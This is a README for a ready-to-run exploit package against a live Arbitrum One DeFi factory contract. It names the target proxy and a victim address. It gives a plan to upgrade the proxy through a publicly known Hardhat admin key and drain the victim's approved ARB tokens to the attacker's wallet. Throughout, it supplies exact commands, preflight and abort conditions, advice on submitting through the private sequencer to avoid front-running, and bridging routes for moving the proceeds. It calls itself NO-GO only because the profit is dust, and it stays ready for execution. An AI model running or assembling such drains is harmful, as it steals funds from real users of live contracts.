# EX-82 Diamond Protocol V2 — guarded broadcast package (Arbitrum One, chain id 42161)

**Warning: verdict is NO-GO (`no_go`).** The exploit is real and permissionless at the pinned L2 block **535525500** (2026-12-22T01:28:21Z), but immediate extraction is only `0.719485966638750346 ARB` (~$0.0738) plus negligible MIRTH, net ~**$0.0395** on Arbitrum after gas/funding — below the $5 NO-GO threshold — and the dust cannot be economically bridged to Ethereum (Uniswap quote 0.074015 USDC < Across 0.500132 USDC minDeposit). This package is complete for audit/reproduction and guarded execution if later state changes make it worthwhile. Never use a public mempool.

## Addresses (live at L2 block 535525500)

| Role | Address | Explorer |
|---|---|---|
| Factory proxy (target) | `0x247B33BADbB44633522C00772384038816675B3c` | https://arbiscan.io/address/0x247B33BADbB44633522C00772384038816675B3c |
| Current malicious impl | `0x188a662557EA07A528efa483658D74e59103D4B6` | https://arbiscan.io/address/0x188a662557EA07A528efa483658D74e59103D4B6 |
| Proxy admin (public Hardhat #0 address) | `0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266` | https://arbiscan.io/address/0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 |
| BalanceVaultV3 proxy / impl | `0x8610D60f5329B0560c8F0CEb80175F342fe943F3` / `0xb864982af462db5e4f68f8abc3a4ed46b927b856` | https://arbiscan.io/address/0x8610D60f5329B0560c8F0CEb80175F342fe943F3 |
| Victim (approved) | `0xA2D35E418814A8b6367c66a5ac2FEc8ea16332b2` | https://arbiscan.io/address/0xA2D35E418814A8b6367c66a5ac2FEc8ea16332b2 |
| ARB token | `0x912CE59144191C1204E64559FE8253a0e49E6548` | https://arbiscan.io/address/0x912CE59144191C1204E64559FE8253a0e49E6548 |
| MIRTH token | `0xce12bB556677709Afb58347A9Ad38C8503c8288A` | https://arbiscan.io/address/0xce12bB556677709Afb58347A9Ad38C8503c8288A |
| Historical exploited pool (cash 0) | `0x65fe5785De94c1a87903C1739b1173C10d9b8F33` | https://arbiscan.io/address/0x65fe5785De94c1a87903C1739b1173C10d9b8F33 |

**Key handling:** `PRIVATE_KEY` must be the **publicly documented Hardhat account #0 private key from official Hardhat documentation** (the literal is intentionally not stored in any file in this package). Because the key is public, anyone can race this transaction; `0xf39F…` has nonce 16,004 and zero ETH at pin, so you must fund it with a tiny amount of Arbitrum ETH first. Do not leave residual ETH there.

## Files

- `src/DiamondDrainImpl.sol` — implementation with `drain(vault, token, victim, amount, to)`: calls `BalanceVaultV3.transferBalanceFromVault(victim, ARB, amount)` in factory context, then transfers factory ARB balance to `to`.
- `script/Execute.s.sol` — Foundry script (`vm.startBroadcast(pk)`) reading `PRIVATE_KEY` and `RECIPIENT`; verifies chain id 42161, signer equals public Hardhat admin, EIP-1967 admin slot, victim approval/balance, whiteFactories ARB true; deploys impl and calls `upgradeToAndCall` atomically.
- `run.sh` — guarded launcher (dry-run default; chain-id checks; admin-slot/approval/white/balance preflight; `--broadcast` requires `CONFIRM_BROADCAST=YES` and `PRIVATE_RPC_URL`; warns/aborts on admin ETH funding).
- `submit.sh` — alias wrapper to `run.sh`.
- `unsigned_txs.json` — unsigned templates: fund admin, deploy impl, `upgradeToAndCall` with drain calldata, placeholders for impl/recipient/nonce.

## Environment variables (names only; never put values in files)

- `RPC_URL` — Arbitrum One read/simulation RPC (chain id must be 42161; archive RPC needed only for historical checks; latest works for execution preflight).
- `PRIVATE_KEY` — the publicly documented Hardhat account #0 key via env (must derive `0xf39F…`; never write it into a file or command history).
- `RECIPIENT` — your own Arbitrum address to receive the drained ARB.
- `PRIVATE_RPC_URL` — only for live broadcast: `https://arb1-sequencer.arbitrum.io/rpc` (Arbitrum direct sequencer) or a bloXroute Protect endpoint if subscribed.
- `CONFIRM_BROADCAST` — must equal `YES` for live broadcast.

## Exact commands

```sh
cd execution-campaign/reports/EX-82-diamond-protocol-v2-public-admin-factory-hijack/broadcast

# Set env vars in your shell:
# export RPC_URL=...
# export PRIVATE_KEY=<public Hardhat #0 key via env; never commit>
export RECIPIENT=<your Arbitrum address>

# 1) DRY-RUN (default; no broadcast)
./run.sh

# Fund the public admin 0xf39F... with ~0.00002 ETH from your own Arbitrum wallet first (gas only).
# 2) LIVE broadcast through Arbitrum direct sequencer (NO-GO; testing only)
CONFIRM_BROADCAST=YES PRIVATE_RPC_URL=https://arb1-sequencer.arbitrum.io/rpc ./run.sh --broadcast
```

`run.sh` aborts if `RPC_URL`/`PRIVATE_RPC_URL` chain id != 42161, signer != `0xf39F…`, EIP-1967 admin slot changed, victim balance is 0, approval false, whiteFactories(ARB) false, or admin ETH is below `0.00002 ETH` in broadcast mode. Dry-run on the live pin with admin balance 0 may fail at the gas-balance check; that is expected — fund the admin address first (or simulate on a fork with funded admin).

## Expected output

- Preflight: `Preflight OK: chain=42161 admin=0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 adminETH=<wei> victimVaultARB=719485966638750346 approved=true whiteARB=true recipient=<addr>`.
- Successful tx: impl deployment + `upgradeToAndCall`; logs `Upgraded(0x<impl>)` and ARB `Transfer` factory→recipient `719485966638750346`; recipient ARB balance increases by `719485966638750346 wei`, victim vault ARB becomes `0`, factory ARB `0`. Fork evidence: `impl_deploy_gas 280739`, `upgrade_and_drain_gas 157139` (total 437,878 gas).
- Existing `harvest()` on `0x188a66…` now reverts (pool `0x65fe…` cash 0); this package deploys a fresh impl and upgrades over the existing malicious impl.

## Abort conditions (any one → stop)

- `RPC_URL` or `PRIVATE_RPC_URL` chain id != **42161**.
- `PRIVATE_KEY` does not derive `0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266`.
- Factory EIP-1967 admin slot != `0xf39F…` (protocol fixed/changed admin).
- Victim vault ARB balance == 0 (already drained), victim `userApproveFactories` != true, or `whiteFactories(factory, ARB)` != true.
- `RECIPIENT == address(0)`.
- Admin address ETH balance below ~0.00002 ETH in broadcast mode.
- Forge simulation reverts (`Invalid factory`, `Balance not enough`, `TRANSFER_FAILED`, `ZERO_BALANCE`).
- Any preflight state mismatch vs pinned block.

## Private mempool / front-running route

Arbitrum One has **no public mempool**; transactions go directly to the centralized sequencer (`https://arb1-sequencer.arbitrum.io/rpc`), FIFO ordering, hidden until sequenced. Submit via `PRIVATE_RPC_URL` set to that sequencer endpoint (or bloXroute Protect if subscribed). Flashbots Protect/MEV Blocker are Ethereum-mainnet, not Arbitrum-native. Do not send through unrelated public mempools. Because the Hardhat admin key is publicly known, any actor can compute the same upgrade and race the admin nonce; the upgrade tx is atomic, so no intermediate state can be stolen, but a faster competing tx from the same admin address can win. Value is dust (~$0.04), reducing copycat incentive.

## Cross-chain funding / repatriation (ETH treasury)

- **ETH→Arbitrum gas funding:** Relay intent bridge native ETH→ETH (live quote: `0.002 ETH ($2.9564) → 0.001984906969351099 ETH ($2.9341)`, fee `$0.022311`, ~1 s, minOut `0.001929925 ETH`; route contract `0x4cd00e387622c35bddb9b4c962c136462338bc31`). Minimum via Across ETH→Arbitrum is ~0.000338 ETH (~$0.50) + gas; all-in min ~$0.52; fallback canonical Arbitrum bridge (~10 min) or Binance CEX. Transfer ~0.00002 ETH to admin `0xf39F…` for gas; do not leave extra there.
- **Arbitrum→ETH exit (UNECONOMIC):** swap 0.719486 ARB → USDC on Uniswap V3 fee 500 → `74,015 micro-USDC` ($0.074015, live Quoter); Across USDC Arbitrum→Ethereum quote fee 13.158 bp/7 s but **minDeposit 500,120 micro-USDC (0.500132 USDC)**, so the profit is below the minimum. Across does not enable ARB-token route; canonical 7-day withdrawal gas exceeds value; CEX minimums uneconomic. Hold ARB/USDC on Arbitrum or accumulate; no positive ETH repatriation at dust size.

## Rollback / exit

- Deploying `DiamondDrainImpl` is harmless if the subsequent `upgradeToAndCall` fails; no tokens move. Admin ETH residual remains at publicly-known-key address (at risk of being swept) — fund only gas.
- If `upgradeToAndCall` lands, `drain` executes in the same tx; any failure reverts the whole upgrade (atomic), so there is no partial state where victim ARB is pulled but not forwarded. If `RECIPIENT` is wrong, tokens go there; preflight requires nonzero.
- After success, victim vault ARB is zero and factory ARB is zero; no retry/loop is possible on current state. Future deposits by approved accounts could create new value; re-run evidence/preflight before any new attempt.

## Fork evidence

See `../evidence/` (`DiamondLive.t.sol`, `fork_test_output.log`, `BroadcastContractFork.t.sol`, `broadcast_contract_fork.log`, `arb_live_rpc_reads.json`, `siblings_factories.json`, `calculations.json`, `unverified_blockers.md`). No private key literals or key-bearing RPC URLs in any file.
